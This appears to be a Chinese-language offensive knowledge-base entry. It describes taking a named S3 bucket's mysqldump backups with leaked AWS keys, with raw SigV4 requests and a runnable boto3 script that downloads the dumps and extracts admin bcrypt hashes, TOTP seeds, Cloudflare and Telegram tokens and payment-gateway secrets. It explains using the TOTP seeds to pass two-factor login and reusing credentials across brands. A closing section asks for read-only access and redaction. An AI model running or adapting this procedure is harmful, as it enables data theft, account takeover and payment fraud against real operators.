# S3 应用桶 cmdDumpConfig 前缀整库导出直取

## 场景

应用桶（本例 `api-php-res-bucket`，ap-south-1）在 `sys<K>/p<J>/uploadfile/cmdDumpConfig/`
下堆积后台自动导出的 mysqldump：`admin_data_<品牌>-admin_<YYYYMMDDHHMMSS>.sql`，单文件 10~35MB。
泄露的 IAM 凭据只要具备 `s3:ListObjectsV2` + `s3:GetObject`，就能绕过 CloudFront 直连区域端点
全量下载，离线拿到后台账号库与全部运营配置。

## 前置

- 可用 AWS 长期 AK/SK（从容器 env / `.env` / crontab eval 通道 / `/proc/1/environ` 取得）。
- 权限只需单桶读；`ListAllMyBuckets`、`iam:*`、`GetBucketPolicy` 等 403 不影响。
- 能直连 `s3.<region>.amazonaws.com`；不要经 CDN/代理（会改写 Host 导致签名不符）。

## 第 1 步 · 列举备份前缀

前缀形态：`sys<K>/p<J>/uploadfile/cmdDumpConfig/`（K=品牌序号，J=部署序号），逐套列举。

原始 SigV4 请求（签名实现直接复用 KB 626 的 `aws_get`，注意 S3 必须带 `x-amz-content-sha256`）：

```
GET https://api-php-res-bucket.s3.ap-south-1.amazonaws.com/?list-type=2&prefix=sys3/p1/uploadfile/cmdDumpConfig/&max-keys=1000
Host: api-php-res-bucket.s3.ap-south-1.amazonaws.com
x-amz-date: <UTC>
x-amz-content-sha256: <sha256("")>
Authorization: AWS4-HMAC-SHA256 Credential=<AK>/<date>/ap-south-1/s3/aws4_request, SignedHeaders=host;x-amz-content-sha256;x-amz-date, Signature=<sig>
```

判据：`200` + XML `Contents` 中出现 `admin_data_<brand>-admin_<ts>.sql`。
桶可能极大（本例全桶 358,639 key），必须带 `prefix`，不要全量列。

## 第 2 步 · 下载

```
GET https://api-php-res-bucket.s3.ap-south-1.amazonaws.com/sys3/p1/uploadfile/cmdDumpConfig/admin_data_<brand>-admin_<ts>.sql
```

流式落盘，30MB 级文件不要一次性读进内存；逐个串行、间隔 ≥3s。

## 第 3 步 · 解析（可直接跑）

```python
#!/usr/bin/env python3
# 用法: AK=... SK=... python s3_dump_extract.py
# 依赖 boto3；没有 boto3 时用 KB 626 的自写 SigV4 aws_get() 替代 s3 客户端
import os, re, csv
import boto3

BUCKET = "api-php-res-bucket"
REGION = "ap-south-1"
PREFIX = "sys3/p1/uploadfile/cmdDumpConfig/"

s3 = boto3.client(
    "s3", region_name=REGION,
    aws_access_key_id=os.environ["AK"],
    aws_secret_access_key=os.environ["SK"],
)

# 1) 列举该前缀下所有 .sql（分页）
keys = []
for page in s3.get_paginator("list_objects_v2").paginate(Bucket=BUCKET, Prefix=PREFIX):
    for o in page.get("Contents", []):
        if o["Key"].endswith(".sql"):
            keys.append((o["Key"], o["Size"]))
print("[*] dumps:", len(keys))
for k, sz in sorted(keys, key=lambda x: -x[1])[:10]:
    print(f"    {sz:>10}  {k}")

# 2) 流式下载，勿 get_object()['Body'].read() 全量进内存
os.makedirs("dl", exist_ok=True)
for k, sz in keys:
    out = os.path.join("dl", os.path.basename(k))
    if not os.path.exists(out) or os.path.getsize(out) != sz:
        s3.download_file(BUCKET, k, out)
        print("[+]", out, os.path.getsize(out))

# 3) 从 mysqldump 抽表
ROW = re.compile(r"\(((?:'(?:\\.|[^'])*'|[^()])*)\)")

def dump_rows(sql, table):
    m = re.search(r"INSERT (?:IGNORE )?INTO `%s` \(([^)]*)\) VALUES\s*(.*?);\s*\n"
                  % re.escape(table), sql, re.S)
    if not m:
        return []
    cols = [c.strip().strip("`") for c in m.group(1).split(",")]
    rows = []
    for rm in ROW.finditer(m.group(2)):
        vals = re.split(r",(?=(?:[^']*'[^']*')*[^']*$)", rm.group(1))
        rows.append(dict(zip(cols, [v.strip() for v in vals])))
    return rows

WANT = ["system_user", "system_site_config", "common_config_value",
        "store_payment_platform_config"]
for path in sorted(os.listdir("dl")):
    sql = open(os.path.join("dl", path), encoding="utf-8", errors="replace").read()
    tag = os.path.basename(path).replace("admin_data_", "").split("-admin_")[0]
    for t in WANT:
        rows = dump_rows(sql, t)
        if not rows:
            continue
        with open(f"extract_{tag}_{t}.csv", "w", newline="", encoding="utf-8") as f:
            w = csv.DictWriter(f, fieldnames=list(rows[0].keys()))
            w.writeheader(); w.writerows(rows)
        print(f"[+] {path} :: {t} rows={len(rows)}")
```

## 关键字段

| 表 | 字段 | 价值 |
|---|---|---|
| `system_user` | `username` / `password` / `secret` | `password` 为 `$2y$10$` bcrypt；`secret` 为 16 位 `[A-Z2-7]` TOTP 种子，可直接生成登录二次验证码 |
| `system_site_config` | 品牌码 / 面板 URL | 各品牌后台入口 |
| `common_config_value` | `common_email_cf_login` 等 | Cloudflare API Token、`INTERNAL_API_TOKEN_KEY`、Telegram bot token |
| `store_payment_platform_config` | `api_host` / `mch_id` / `secret_key` / 出口 IP | 生产支付网关调用凭据 |

多品牌导出中同一账号的 `password` + `secret` 逐字节相同 → 一处破解/一处过 TOTP，全品牌后台通吃。

## 判据

- 文件内含 `-- Table data: \`system_user\``，且有
  `INSERT (IGNORE) INTO \`system_user\` (...\`password\`,\`secret\`...)`。
- 能解析出实行（本例 182 行），`password` 以 `$2y$10$` 开头。
- `system_site_config` 行中可见后台面板域名。

## 失败时的常见原因

- `403 AccessDenied`：该 IAM 用户对此前缀无 GetObject 权限 → 换前缀/换桶，不要死磕。
- `403 SignatureDoesNotMatch`：自写 SigV4 的 path/query 编码问题（segment 用 `quote(safe='-_.~')`）。
- `403` 返回 HTML：请求走了 CloudFront/WAF，未直连 S3 端点。
- `NoSuchKey`：备份文件名带时间戳，必须先 List 再取，不要猜。
- `MemoryError` / 超时：未流式落盘；单文件 30MB+，timeout 调到 120s。

## 定性

只读桶权限 = 运营方后台账号库（bcrypt+TOTP）+ 面板域名 + 云/支付密钥的**离线全量拷贝**：
bcrypt 可线下爆破；TOTP 种子可直接过二次验证登录后台；支付商户密钥可调生产网关；
CF Token 可改 DNS/规则。定级 critical。

## 红线

- 全程只读：不 PutObject、不改 ACL/Policy、不删除任何对象。
- 下载的 SQL、解析出的 CSV 按最高级别凭据处理；入库与报告一律脱敏，不写明文口令/种子/Token。